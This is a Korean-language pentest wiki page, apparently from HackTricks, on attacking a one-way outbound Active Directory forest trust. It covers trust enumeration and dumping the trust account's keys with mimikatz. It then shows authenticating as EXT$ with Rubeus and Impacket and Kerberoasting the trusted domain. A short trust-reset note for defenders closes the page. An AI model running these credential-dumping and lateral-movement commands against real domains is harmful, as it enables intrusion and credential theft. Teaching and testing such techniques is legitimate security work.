# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>외부 포리스트 도메인 - 단방향(아웃바운드)

{{#include ../../banners/hacktricks-training.md}}

이 시나리오에서는 **사용자의 도메인**이 **다른 도메인/포리스트**의 보안 주체에게 일부 **권한**을 **신뢰**합니다.

## <span class="translation-source-anchor" id="enumeration"></span>열거

### <span class="translation-source-anchor" id="outbound-trust"></span>아웃바운드 트러스트

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

AD 모듈을 사용할 수 있다면 **신뢰 도메인 개체(TDO)** 도 직접 검사하세요. 그러면 나중에 간편한 공격 경로가 **FSP/그룹 악용**인지 **트러스트 계정 악용**인지 판단할 때 필요한 원시 LDAP 기반 트러스트 데이터를 얻을 수 있습니다:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

`CN=ForeignSecurityPrincipals`의 외부 보안 주체에 실제로 어떤 권한이 부여되었는지도 열거해야 합니다. 흔히 발견되는 권한은 다음과 같습니다:

- 현재 도메인의 서버/DC에 대한 **로컬 관리자** 권한
- 사용자/컴퓨터/GPO에 대한 ACL을 보유한 **사용자 지정 도메인 그룹**의 구성원 자격
- **컴퓨터 개체**를 수정할 권한. 트러스트 구성이 허용하면 나중에 [RBCD](resource-based-constrained-delegation.md)로 이어질 수 있습니다.

## <span class="translation-source-anchor" id="trust-account-attack"></span>트러스트 계정 공격

도메인/포리스트 **B**에서 도메인/포리스트 **A**로 단방향 트러스트를 만들면(**B가 A를 신뢰**하면), **B**를 위한 **트러스트 계정**이 **A**에 생성됩니다. **A**의 아웃바운드 트러스트 관점에서 이는 유용합니다. 나중에 **B** (신뢰하는 측)를 침해하면 그곳에서 트러스트 비밀을 덤프하고 `B$`로 **A**에 인증할 수 있기 때문입니다.<sup>[[1]](#references)</sup>

여기서 반드시 이해해야 할 점은 트러스트 계정의 암호와 Kerberos 자료를 **신뢰하는** 도메인의 도메인 컨트롤러에서 다음을 사용해 추출할 수 있다는 것입니다:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

이는 **신뢰받는** 도메인에 생성된 트러스트 계정이 활성화된 보안 주체이며, 해당 도메인에서 일반 도메인 사용자와 동일한 기본 권한을 갖기 때문입니다. 이 권한만으로도 LDAP 열거를 시작하고, 티켓을 요청하고, 다음 권한 상승 경로를 찾기에 충분한 경우가 많습니다.<sup>[[1]](#references)</sup>

`ext.local`이 **신뢰하는** 도메인이고 `root.local`이 **신뢰받는** 도메인인 시나리오에서는 `root.local` 내부에 `EXT$`라는 사용자 계정이 생성됩니다. `ext.local`에서 트러스트 키를 덤프하면 `root.local`에 대해 `root.local\EXT$`로 사용할 수 있는 자격 증명이 드러납니다:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

그런 다음 추출한 **RC4** 키를 사용해 `root.local` 내부에서 `root.local\EXT$`로 인증합니다:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

그 후 해당 보안 주체로 신뢰받는 도메인을 열거합니다. 예를 들어 `root.local`에서 중요한 SPN을 대상으로 Kerberoasting을 수행할 수 있습니다:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Linux에서

**RC4** 트러스트 계정 키를 복구했다면, Impacket을 사용해 Linux에서도 같은 방법을 쓸 수 있습니다:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

**RC4**가 허용되지 않으면 복구한 **평문 암호** (또는 파생된 **AES** 키)를 사용하고, 해당 발판에서 일반적인 [해시 오버패스/키 패스](over-pass-the-hash-pass-the-key.md) 및 [Kerberoast](kerberoast.md) 작업 흐름을 재사용하세요.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>키 자료 관련 주의 사항

**트러스트 키**와 **트러스트 계정 자격 증명**을 혼동하지 마세요:<sup>[[1]](#references)</sup>

- 단방향 트러스트에서는 양쪽 모두 **TDO**를 저장하지만, 실제 **`EXT$` 사용자 계정은 트러스트되는 도메인에만 존재합니다**.
- 현재 트러스트 계정 암호는 TDO 트러스트 보안 정보(`NewPassword` / 현재 트러스트 키)에 반영됩니다.
- `asktgt`에서 트러스트 계정으로 재사용하기 가장 간편한 아티팩트는 **RC4** 트러스트 키입니다. 기본 설정에서는 트러스트 계정의 `msDS-SupportedEncryptionTypes` 값이 비어 있는 경우가 많으므로, 대개 이 키가 작동하는 암호화 유형입니다.
- **AES 트러스트 키**를 생각하고 있다면, 솔트가 다르므로 트러스트 계정의 AES 키와 서로 바꿔 쓸 수 없다는 점을 기억하세요.

따라서 이 페이지의 기법에는 덤프한 **RC4** 자료나 복구한 **평문** 암호를 사용하는 것이 좋습니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>평문 트러스트 암호 수집

이전 흐름에서는 **평문 암호** (이 역시 **mimikatz로 덤프한** 값)를 사용하는 대신 트러스트 해시를 사용했습니다.<sup>[[1]](#references)</sup>

mimikatz의 \[ CLEAR ] 출력을 16진수에서 변환하고 널 바이트 `\x00`를 제거하면 평문 암호를 얻을 수 있습니다:<sup>[[1]](#references)</sup>

![트러스트 계정 공격 - 평문 트러스트 암호 수집: mimikatz의 ( CLEAR ) 출력을 16진수에서 변환하고 널...](<../../images/image (938).png>)

트러스트 관계를 만들 때 사용자가 트러스트 암호를 직접 입력해야 하는 경우가 있습니다. 이 시연에서 키는 원래 트러스트 암호이므로 사람이 읽을 수 있습니다. 키가 순환하면서(기본값: 30일마다) 평문은 대개 사람이 읽을 수 없게 되지만, 기술적으로는 여전히 사용할 수 있습니다.<sup>[[1]](#references)</sup>

트러스트 계정의 Kerberos 비밀 키로 TGT를 요청하는 대신, 평문 암호를 사용해 해당 트러스트 계정으로 일반 인증을 수행할 수 있습니다. 여기서는 `ext.local`에서 `root.local`을 조회해 `Domain Admins` 그룹의 구성원을 확인합니다:<sup>[[1]](#references)</sup>

![트러스트 계정 공격 - 평문 트러스트 암호 수집: 평문 암호를 사용하면 트러스트 계정으로 일반 인증을 수행할 수 있습니다. 이는 TGT를 요청하는 대신 사용할 수 있습니다...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>실질적인 제약 사항

> [!WARNING]
> 트러스트 계정은 다루기 까다로운 보안 주체입니다. **RUNAS / console / RDP**와 같은 대화형 로그온은 일반적인 사용 방식이 아니며, **NTLM** 인증 시도는 `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT` 오류로 실패할 수 있습니다. 대신 **Kerberos 네트워크 로그온** (`asktgt`, LDAP, CIFS, Kerberoast)을 계획하세요.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>지속성 / 정리 참고 사항

방어자가 트러스트하는 도메인이 침해된 사실을 알게 되면, `netdom trust ... /resetOneSide ...`를 사용해 **양쪽 모두**에서 트러스트 보안 정보를 변경해야 합니다. 운영자 관점에서 중요한 점은 **수동으로 재설정하면 기존 트러스트 자료가 즉시 무효화되는** 반면, 일반적인 트러스트 암호 순환은 교체 기간 동안 현재 값과 이전 값을 모두 유지한다는 것입니다.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [도메인 간 보안 경계로서의 SID 필터? (7부) – 트러스트 계정 공격 – 트러스트하는 쪽에서 트러스트되는 쪽으로](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [AD 포리스트 복구 – 트러스트 암호 재설정](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
